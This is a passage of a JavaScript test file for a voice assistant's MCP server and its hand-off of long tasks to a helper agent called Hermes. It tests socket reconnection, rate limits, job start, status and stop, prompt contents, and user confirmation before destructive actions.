  assert.equal((await never.kit.call('search_web', { question: 'x' })).ok, true);
  // Stopped while waiting its turn: nothing's done.
  const stop = new AbortController();
  stop.abort();
  assert.equal((await kitRig().kit.call('use_computer', { task: 'open Notes' }, { signal: stop.signal })).stopped, true);
});

test('tell_user says a line like a reminder, a few times an hour at most', () => {
  const j = kitRig();
  const call = (text) => j.kit.call('tell_user', { text });
  return (async () => {
    assert.equal((await call('  The 9:05 to Austin   is delayed.  ')).ok, true);
    assert.deepEqual(j.told, [{ text: 'The 9:05 to Austin is delayed.', chat: 'phone-1' }]);
    assert.equal((await call('')).ok, false);
    for (let i = 1; i < TELL_LIMITS.anHour; i += 1) assert.equal((await call(`line ${i}`)).ok, true);
    const over = await call('one too many');
    assert.equal(over.ok, false);
    assert.match(over.text, /told enough this hour/);
    j.tick(3600_001);
    assert.equal((await call('an hour on')).ok, true);
    assert.equal(j.told.length, TELL_LIMITS.anHour + 1);
  })();
});

test('over MCP, on a socket of its own, through a bridge that stays: Hermes lists and calls them, and finds him again after he restarts', async (t) => {
  const dir = scratch(t);
  const file = path.join(dir, 'hermes.sock');
  const j = kitRig();
  const open = () => createMcpSocket({ file, what: 'Hermes', server: createMcpServer({ tools: j.kit, version: '0.1.0' }) });
  let socket = open();
  assert.equal(await socket.start(), true);
  assert.equal(fs.statSync(file).mode & 0o777, 0o600, 'with no group named, only the user’s own programs');
  const child = spawn(process.execPath, [BRIDGE], { env: { ...process.env, JESTER_MCP_SOCKET: file, JESTER_MCP_STAY: '1' }, stdio: ['pipe', 'pipe', 'inherit'] });
  t.after(() => child.kill());
  const got = [];
  let pending = '';
  child.stdout.setEncoding('utf8');
  child.stdout.on('data', (chunk) => {
    pending += chunk;
    const lines = pending.split('\n');
    pending = lines.pop();
    for (const line of lines) if (line.trim()) got.push(JSON.parse(line));
  });
  const ask = async (message) => {
    child.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', ...message })}\n`);
    return until(() => got.find((one) => one.id === message.id), `an answer to ${message.id}`);
  };
  const hello = await ask({ id: 1, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'hermes', version: '1.0.0' } } });
  assert.equal(hello.result.serverInfo.name, 'jester');
  const list = await ask({ id: 2, method: 'tools/list' });
  assert.deepEqual(list.result.tools.map((tool) => tool.name).sort(), [...HERMES_TOOLS, 'tell_user'].sort());
  const done = await ask({ id: 3, method: 'tools/call', params: { name: 'use_computer', arguments: { task: 'open Notes' } } });
  assert.match(done.result.content[0].text, /^It worked/);
  assert.equal((await ask({ id: 4, method: 'tools/call', params: { name: 'big_job', arguments: { op: 'start', task: 'x' } } })).error.code, -32602, 'not offered, so not there to call');
  // Jester restarts: the bridge stays, says he's away meanwhile, and finds him again without a new handshake.
  await socket.stop();
  const away = await ask({ id: 5, method: 'tools/call', params: { name: 'use_computer', arguments: { task: 'open Mail' } } });
  assert.match(away.error.message, /isn’t answering right now/);
  socket = open();
  assert.equal(await socket.start(), true);
  t.after(() => socket.stop());
  const back = await until(async () => {
    const id = `r${Date.now()}`;
    const answer = await ask({ id, method: 'tools/call', params: { name: 'use_computer', arguments: { task: 'open Mail' } } });
    return answer.result ? answer : (await pause(200), null);
  }, 'the bridge finding him again', 8000);
  assert.match(back.result.content[0].text, /^It worked/);
  assert.equal(child.exitCode, null, 'it never left');
});

// 2026-12-10: only what hadn't reached him yet was answered by the bridge when he went. A call he was in the middle of
// got no answer at all, and Hermes waits a quarter of an hour for one.
test('a call he was in the middle of when he restarted is answered by the bridge: it may or may not have been done', async (t) => {
  const dir = scratch(t);
  const file = path.join(dir, 'hermes.sock');
  let begun = 0;
  // A task on the user's computer, which takes as long as it takes.
  const tools = {
    defs: () => [{ name: 'use_computer', description: 'x', input_schema: { type: 'object', properties: {} } }],
    call: () => new Promise(() => void (begun += 1))
  };
  const open = () => createMcpSocket({ file, what: 'Hermes', server: createMcpServer({ tools, version: '0.1.0' }) });
  let socket = open();
  assert.equal(await socket.start(), true);
  const child = spawn(process.execPath, [BRIDGE], { env: { ...process.env, JESTER_MCP_SOCKET: file, JESTER_MCP_STAY: '1' }, stdio: ['pipe', 'pipe', 'inherit'] });
  t.after(() => child.kill());
  const got = [];
  let pending = '';
  child.stdout.setEncoding('utf8');
  child.stdout.on('data', (chunk) => {
    pending += chunk;
    const lines = pending.split('\n');
    pending = lines.pop();
    for (const line of lines) if (line.trim()) got.push(JSON.parse(line));
  });
  const send = (message) => child.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', ...message })}\n`);
  send({ id: 1, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'hermes', version: '1.0.0' } } });
  await until(() => got.find((one) => one.id === 1), 'his hello');
  send({ id: 7, method: 'tools/call', params: { name: 'use_computer', arguments: { task: 'sort the folder' } } });
  await until(() => begun === 1, 'the call reaching him');
  assert.equal(got.find((one) => one.id === 7), undefined, 'still at work');
  await socket.stop();
  const lost = await until(() => got.find((one) => one.id === 7), 'an answer to the call he was in the middle of');
  assert.equal(lost.error.code, -32603);
  assert.match(lost.error.message, /while this was under way.*may or may not have been done/);
  assert.equal(got.filter((one) => one.id === 7).length, 1, 'answered once');
  assert.equal(got.filter((one) => one.id === 1).length, 1, 'what he’d answered himself isn’t answered again');
  // He's back: the next call is his to answer, as before.
  socket = open();
  assert.equal(await socket.start(), true);
  t.after(() => socket.stop());
  await until(async () => {
    const id = `p${Date.now()}`;
    send({ id, method: 'ping' });
    await pause(250);
    return got.find((one) => one.id === id && one.result);
  }, 'the bridge finding him again', 8000);
});

test('a socket opened to a group that isn’t there isn’t opened at all', async (t) => {
  if (process.platform === 'win32') return;
  const file = path.join(scratch(t), 'hermes.sock');
  const socket = createMcpSocket({ file, group: 'no-such-group-jester-test', server: createMcpServer({ tools: kitRig().kit }) });
  assert.equal(await socket.start(), false);
  assert.equal(fs.existsSync(file), false);
  assert.equal(groupId('no-such-group-jester-test'), null);
  assert.equal(groupId('staff', { readFileSync: () => 'wheel:*:0:root\nstaff:*:20:root\n' }), 20);
});

// ——— The tool, and his map (mcp/tools.js, connections.js, work-cards.js, brain.js) ———

test('big_job hands a job on and says only that it’s started; how it stands, more for it and stopping it go by a few of its words', async () => {
  const calls = [];
  const tools = createTools({
    jobs: {
      start: async (asked) => (calls.push(['start', asked]), asked.task.includes('third') ? { ok: false, busy: true, why: '2 jobs are already at work: “A” and “B”' } : asked.task.includes('down') ? { ok: false, down: true, why: 'Hermes didn’t answer' } : { ok: true, job: { id: 'j1' }, ...(asked.task.includes('again') ? { already: true } : {}) }),
      status: (which) => (calls.push(['status', which]), { ok: true, text: 'At work for 3 minutes: “Plan a trip”. Right now: searching the web, 12 steps in.' }),
      add: async (which, text) => (calls.push(['add', which, text]), which === 'gone' ? { ok: false, why: 'it’s already over' } : { ok: true }),
      stop: async (which) => (calls.push(['stop', which]), { ok: true })
    }
  });
  assert.ok(tools.defs({ jobs: true }).some((tool) => tool.name === 'big_job'));
  assert.ok(!tools.defs({ computer: true, web: true, notes: true }).some((tool) => tool.name === 'big_job'), 'not offered where there’s no Hermes');
  assert.equal(tools.quick('big_job'), true, 'done at once: what he says of it is his model’s, once it knows it started');
  const begun = await tools.call('big_job', { op: 'start', task: 'Plan a three-day trip to Austin:\n  flights, a hotel near 6th Street.' }, { said: 'jester plan my Austin trip' });
  assert.deepEqual([begun.ok, begun.phrase, begun.started], [true, true, true]);
  assert.match(begun.text, /It isn’t done, and you don’t know yet how it will go/);
  assert.deepEqual(calls[0], ['start', { task: 'Plan a three-day trip to Austin:\n flights, a hotel near 6th Street.', said: 'jester plan my Austin trip' }]);
  assert.match((await tools.call('big_job', { op: 'start', task: 'again' })).text, /already at work from before/);
  assert.match((await tools.call('big_job', { op: 'start', task: 'a third' })).text, /It wasn’t started: 2 jobs are already at work.*ask whether to stop one of those or wait/);
  assert.match((await tools.call('big_job', { op: 'start', task: 'while down' })).text, /It couldn’t be started: Hermes didn’t answer/);
  assert.match((await tools.call('big_job', { op: 'start' })).text, /"task" is needed/);
  const stands = await tools.call('big_job', { op: 'status', which: 'the trip' });
  assert.deepEqual([stands.ok, stands.untrusted, stands.phrase], [true, true, true]);
  assert.match(stands.text, /^At work for 3 minutes.*Answer what they asked from that/);
  assert.equal((await tools.call('big_job', { op: 'add', which: 'trip', text: 'also check Sunday' })).ok, true);
  assert.deepEqual(calls.at(-1), ['add', 'trip', 'also check Sunday']);
  assert.match((await tools.call('big_job', { op: 'add', which: 'gone', text: 'x' })).text, /It wasn’t added: it’s already over/);
  assert.match((await tools.call('big_job', { op: 'add' })).text, /"text" is needed/);
  assert.equal((await tools.call('big_job', { op: 'stop' })).ok, true);
  assert.match((await tools.call('big_job', { op: 'pause' })).text, /"op" must be one of/);
  assert.match((await createTools({}).call('big_job', { op: 'start', task: 'x' })).text, /can’t be handed on from here/);
});

test('Hermes is on his map only where it’s set up, and stands as it answers', () => {
  const mac = { computer: 'Mac', web: true, notes: true, chrome: true, messages: true, scripts: true };
  assert.ok(!cardsFor(mac).some((card) => card.id === 'jobs'));
  assert.ok(!standing(mac).has('jobs'));
  assert.ok(!directory({ cards: cardsFor(mac) }).includes('big_job'));
  assert.equal(standingLine(standing(mac)), '');
  const up = { ...mac, jobs: true };
  // Every card but the iPhone's, which is only on his server (cardsFor: `phoneDo`).
  assert.equal(cardsFor(up).length, CONNECTIONS.length - 1);
  assert.equal(cardsFor({ ...up, phoneDo: [] }).length, CONNECTIONS.length);
  assert.deepEqual(standing(up).get('jobs'), { status: 'ready', why: '' });
  assert.match(directory({ cards: cardsFor(up) }), /- Hermes, for big jobs \(big_job\): for research across several sources.*Not for one thing a single tool of yours does in one go/);
  const down = standing({ ...mac, jobs: false, jobsWhy: 'Hermes isn’t answering right now' });
  assert.equal(down.get('jobs').status, 'off');
  assert.equal(standingLine(down), 'How your connections stand right now: Hermes, for big jobs: off, as Hermes isn’t answering right now.');
  assert.equal(connectionOf('big_job').id, 'jobs');
  assert.equal(gistOf('big_job', { op: 'start', task: 'Plan a trip to Austin.' }), 'plan a trip to Austin');
});

test('his prompt and what he can do speak of big jobs only where there’s a Hermes', () => {
  const parts = { facts: 'F', known: 'K', live: 'L', bracketed: 'B', abilities: 'A' };
  assert.ok(!brainPrompt(parts).includes('big_job'));
  assert.match(brainPrompt({ ...parts, jobs: true }), /big_job hands it to Hermes, your helper.*One thing a tool above does in a single go is never a big job/);
  assert.ok(!abilitiesPart({ computer: 'Mac', tooled: true }).includes('Hermes'));
  assert.ok(!abilitiesPart({ computer: 'Mac', jobs: true }).includes('Hermes'), 'only with his tools: asked for JSON, there’s no way to hand one on');
  assert.match(abilitiesPart({ computer: 'Mac', jobs: false, tooled: true }), /Hand a long or hard job to Hermes/);
});

test('a job begun is a row on his card, and its own live card while it works; asking after one shows nothing', () => {
  assert.equal(showsWork('big_job'), false, 'the job puts its own card up, for as long as it works');
  assert.deepEqual(toolItem('big_job', { op: 'start', task: 'plan a trip to Austin.' }, { ok: true, started: true, phrase: true, text: 'It has started…' }), { tool: 'big_job', label: 'Job: Plan a trip to Austin', ok: true, text: 'Started' });
  assert.deepEqual(toolItem('big_job', { op: 'start', task: 'plan a trip' }, { ok: false, text: 'It couldn’t be started…' }), { tool: 'big_job', label: 'Job: Plan a trip', ok: false, text: 'Didn’t start' });
  assert.equal(toolItem('big_job', { op: 'status' }, { ok: true, text: '…' }), null);
  assert.equal(toolItem('big_job', { op: 'stop' }, { ok: true, text: '…' }), null);
  assert.equal(workLabel('big_job', { task: 'plan a trip to Austin.' }), 'Plan a trip to Austin');
  assert.equal(workLabel('remember', {}), 'Remembering that');
});

// ——— The whole way through: his conversation, the tool, a job, and its end (conversation.js) ———

let callIds = 0;
/** A reply of his model's: its words, and what it calls. */
const says = (text, ...calls) => {
  const made = calls.map(([name, input]) => ({ id: `toolu_h${++callIds}`, name, input: input || {} }));
  return { text, calls: made, content: [...(text ? [{ type: 'text', text }] : []), ...made.map((call) => ({ type: 'tool_use', ...call }))] };
};

/** A conversation whose model takes tools, with pretend hands; `jobs`: what it hands big jobs to. */
function talking({ script, jobs = null, can = { computer: 'Mac', chrome: true, web: true }, allow = true, hold = null, matcher = () => false, scripts = null }) {
  const said = [];
  const entries = [];
  const requests = [];
  const ran = [];
  const questions = [];
  const cancels = [];
  const assistant = { asking: false, running: false, answer: () => undefined, cancel: () => void cancels.push(ran.at(-1)?.text || ''), confirm: async (label) => (questions.push(label), allow), inquire: async () => null };
  const conversation = createConversation({
    chat: async () => ({ say: 'Asked the old way.', do: '' }),
    speaker: { say: async (line) => void said.push(line), stop: () => undefined },
    memory: { add: (who, text) => entries.push({ who, text }), take: () => false, current: () => entries.map((entry) => ({ ...entry })), idleFor: () => null, startNew: () => [] },
    recollections: { keep: async () => undefined, relevant: () => [] },
    commands: {
      // The matcher on their Mac (voice-runner.js knows): what it takes is done with no model asked.
      knows: async (text) => matcher(text),
      risky: async (text) => /delete/i.test(text),
      run: async (text, saidWords, context, more) => {
        ran.push({ text, more });
        if (hold && /slowly/.test(text)) await hold;
        return { outcome: { ok: true, text: 'Done.' } };
      },
      ...(jobs ? { jobs } : {})
    },
    assistant,
    ...(scripts ? { scripts } : {}),
    abilities: () => can,
    connections: { theirs: () => ({}), learned: () => ({}), recall: () => [], learn: () => undefined },
    show: () => undefined,
    brain: {
      ready: async () => true,
      ask: async (request) => {
        requests.push(request);
        const reply = script.shift();
        if (!reply) throw new Error('the script ran out');
        if (request.onText && reply.text) request.onText(reply.text);
        return reply;
      }
    },
    ways: createWays({ storage: { get: async () => ({}), set: async () => undefined } })
  });
  return { conversation, said, entries, requests, ran, questions, assistant, cancels };
}

test('asked for something big, he hands it to Hermes, says only that he’s started, and the job goes on behind the conversation', async (t) => {
  const j = await rig(t);
  const c = talking({
    can: { computer: 'Mac', chrome: true, web: true, jobs: true },
    jobs: { start: (asked) => j.jobs.start({ ...asked, chat: 'local' }), status: () => ({ ok: true, text: 'none' }), add: async () => ({ ok: false }), stop: async () => ({ ok: false }) },
    script: [
      says('Let me get going on that.', ['big_job', { op: 'start', task: 'Compare the three laptops the user bookmarked in Chrome and write up which one to buy, with prices.' }]),
      says('It’s under way. I’ll tell you when the write-up’s ready.')
    ]
  });
  await c.conversation.told('jester, compare the three laptops I bookmarked and write up which to buy');
  const offered = c.requests[0].tools.map((tool) => tool.name);
  assert.ok(offered.includes('big_job'));
  assert.match(c.requests[0].system, /- Hermes, for big jobs \(big_job\): for research across several sources/);
  assert.match(c.requests[0].system, /big_job hands it to Hermes, your helper/);
  assert.match(c.requests[0].system, /Hand a long or hard job to Hermes, your helper for big jobs \(big_job\)/);
  const back = c.requests[1].messages.at(-1).content[0];
  assert.match(back.content, /^It has started, and is at work in the background/);
  assert.equal(back.is_error, undefined);
  assert.equal(c.said.at(-1), 'It’s under way. I’ll tell you when the write-up’s ready.');
  assert.ok(!c.said.some((line) => /done|finished/i.test(line)), 'nothing said of how it went: it hasn’t');
  assert.equal(j.fake.seen.started.length, 1);
  assert.match(j.fake.seen.started[0].body.input, /^Compare the three laptops the user bookmarked.*The user’s own words when they asked: “jester, compare the three laptops I bookmarked and write up which to buy”/s);
  assert.equal(c.ran.length, 0, 'nothing went to the computer: the job is Hermes’s');
  // Behind the conversation it ends, and is there to be told.
  j.fake.end(j.fake.seen.started[0].id, 'completed', { output: 'The Air is the one to buy, at $999.' });
  const ended = await until(() => j.done[0], 'the job ending');
  assert.equal(jobWords(ended).spoken, 'The Air is the one to buy, at $999.');
});

test('where there’s no Hermes he has no such tool, and his prompt says nothing of one', async () => {
  const c = talking({ script: [says('Sure, the Air.')] });
  await c.conversation.told('which laptop should I buy');
  assert.ok(!c.requests[0].tools.some((tool) => tool.name === 'big_job'));
  assert.ok(!/Hermes|big_job/.test(c.requests[0].system));
});

test('a chat’s hands, lent to Hermes’s tools: the same commands, asked the same way before what could do harm', async () => {
  const c = talking({ script: [], allow: false });
  const { hands } = c.conversation;
  assert.equal(hands.busy, false);
  c.assistant.running = true;
  assert.equal(hands.busy, true);
  c.assistant.running = false;
  const safe = await hands.run('open Notes', { where: 'computer', overheard: true });
  assert.deepEqual(safe.outcome, { ok: true, text: 'Done.' });
  // Other people's words are in play for every call of Hermes's: what could do harm is asked first, and a no is a no.
  const refused = await hands.run('delete the top three emails', { where: 'computer', overheard: true });
  assert.deepEqual(c.questions, ['Go ahead and delete the top three emails']);
  assert.deepEqual(refused.outcome, { ok: false, text: 'The user said no to that.' });
  assert.equal(c.ran.length, 1);
  assert.equal(await hands.confirm('Let the job go ahead with this: recursive delete'), false);

  // A job stopped while its task is at work on their computer: that task is called off. A stop that comes once the
  // task is over calls off nothing: what the user has him doing since isn't the job's.
  let release;
  const slow = talking({ script: [], hold: new Promise((resolve) => (release = resolve)) });
  const stop = new AbortController();
  const working = slow.conversation.hands.run('sort the folder slowly', { where: 'computer', overheard: true, signal: stop.signal });
  await until(() => slow.ran.length === 1, 'the task beginning');
  stop.abort();
  assert.deepEqual(slow.cancels, ['sort the folder slowly']);
  release();
  await working;
  const late = new AbortController();
  await slow.conversation.hands.run('open Notes', { where: 'computer', overheard: true, signal: late.signal });
  late.abort();
  assert.equal(slow.cancels.length, 1, 'over, it’s nobody’s to stop');
});

test('on the phone a big job is a live card with its step and a Stop, said to be in the background, not on a Mac', async () => {
  const { isMacTask, macTaskCard } = await import('../desktop/src/home/phone.js');
  const { macTaskView, toolView } = await import('../desktop/src/home/cards.js');
  const work = { id: 'job-abc', tool: 'big_job', label: 'Plan a trip to Austin', text: 'Searching the web', state: 'doing', stoppable: true };
  assert.equal(isMacTask(work), true);
  const card = macTaskCard(work);
  assert.deepEqual(card, { kind: 'tool', id: 'mac-job-abc', live: true, work: 'job-abc', job: true, task: 'Plan a trip to Austin', step: 'Searching the web', stoppable: true });
  const view = macTaskView(card);
  assert.deepEqual([view.label, view.title, view.icon, view.live.step, view.live.stop], ['A big job, in the background', 'Plan a trip to Austin', 'i-chip', 'Searching the web', 'ready']);
  assert.equal(macTaskView(macTaskCard(work, true)).live.stop, 'stopping');
  const over = toolView(macTaskCard({ ...work, state: 'done', text: 'Done', stoppable: false }));
  assert.equal(over.label, 'Done', 'and over, no Mac is named either');
});

test('a client of today is told how long it may keep what he lists, as the protocol requires; one of before isn’t', async () => {
  const META = { 'io.modelcontextprotocol/protocolVersion': '2026-07-28', 'io.modelcontextprotocol/clientInfo': { name: 'hermes', version: '1.0.0' }, 'io.modelcontextprotocol/clientCapabilities': {} };
  const talk = (server) => {
    const got = [];
    const client = server.connect((line) => got.push(JSON.parse(line)));
    return async (message) => {
      await client.receive(JSON.stringify({ jsonrpc: '2.0', ...message }));
      await new Promise((resolve) => setImmediate(resolve));
      return got.at(-1);
    };
  };
  const tools = kitRig().kit;
  // Hermes's client checks what it's sent: without both, it refused the list (2026-12-10, on the server).
  const ask = talk(createMcpServer({ tools, ttlMs: 300_000 }));
  for (const method of ['server/discover', 'tools/list', 'resources/list', 'resources/templates/list', 'prompts/list']) {
    const { result } = await ask({ id: method, method, params: { _meta: META } });
    assert.deepEqual([result.resultType, result.ttlMs, result.cacheScope], ['complete', 300_000, 'private'], method);
  }
  const called = await ask({ id: 'c', method: 'tools/call', params: { name: 'search_notes', arguments: { query: 'food' }, _meta: META } });
  assert.equal('ttlMs' in called.result, false, 'what a tool did is nobody’s to keep');
  // Unless told otherwise, a list is to be asked for again each time: what's offered follows what's connected.
  const plain = talk(createMcpServer({ tools }));
  assert.equal((await plain({ id: 1, method: 'tools/list', params: { _meta: META } })).result.ttlMs, 0);
  // A client from before these: answered as it always was.
  await plain({ id: 2, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'old', version: '1' } } });
  const old = await plain({ id: 3, method: 'tools/list' });
  assert.deepEqual(Object.keys(old.result), ['tools']);
});

test('with Hermes there, a search or a piece of research is his model’s to place, not the matcher’s; without, it’s the matcher’s as it was', async (t) => {
  // The matcher on the Mac takes anything that begins "research", "search", "look up" (search-routing.js), and what
  // it takes never reaches his model. 2026-12-10: so the first job asked of Hermes never reached Hermes.
  const matcher = (text) => /^(?:research|search|look up|open)\b/i.test(text);
  const asked = 'research the three best-rated ramen places near me and write up which to try first';
  const j = await rig(t);
  const jobs = { start: (one) => j.jobs.start({ ...one, chat: 'local' }), status: () => ({ ok: true, text: 'none' }), add: async () => ({ ok: false }), stop: async () => ({ ok: false }) };
  const can = { computer: 'Mac', chrome: true, web: true, jobs: true };
  const c = talking({ can, jobs, matcher, script: [says('', ['big_job', { op: 'start', task: 'Find the three best-rated ramen places near the user and write up which to try first.' }]), says('I’m on it. I’ll tell you when the write-up’s ready.')] });
  await c.conversation.told(asked);
  assert.equal(c.requests.length, 2, 'his model was asked');
  assert.equal(c.ran.length, 0, 'the matcher’s way (read in the background, then by hand on the Mac) wasn’t taken');
  assert.equal(j.fake.seen.started.length, 1, 'and the job reached Hermes');
  assert.deepEqual(c.said, ['I’m on it. I’ll tell you when the write-up’s ready.']);
  // A quick look-up is placed by his model too: search_web's, with no job begun.
  const quick = talking({ can, jobs, matcher, script: [says('Let me check.', ['search_web', { question: 'who won the Penn State game last night' }]), says('Penn State won, 31 to 17.')] });
  await quick.conversation.told('look up who won the Penn State game last night');
  assert.equal(quick.requests.length, 2);
  assert.equal(j.fake.seen.started.length, 1);
  // What isn't a search is the matcher's still, with Hermes there or not: "open Spotify" needs no model.
  const plain = talking({ can, jobs, matcher, script: [] });
  await plain.conversation.told('open Spotify');
  assert.deepEqual([plain.requests.length, plain.ran.map((one) => one.text)], [0, ['open Spotify']]);
  // One of their own scripts that begins that way is the matcher's: it's theirs to run, not a search.
  const scripted = talking({ can, jobs, matcher, script: [], scripts: { mentions: (text) => /search ?lights/i.test(text), asksFirst: () => false, label: () => '', fromModel: () => null } });
  await scripted.conversation.told('search lights on');
  assert.deepEqual([scripted.requests.length, scripted.ran.length], [0, 1]);
  // And with no Hermes, a search is the matcher's, as it always was.
  const without = talking({ matcher, script: [] });
  await without.conversation.told(asked);
  assert.deepEqual([without.requests.length, without.ran.map((one) => one.text)], [0, [asked]]);
});
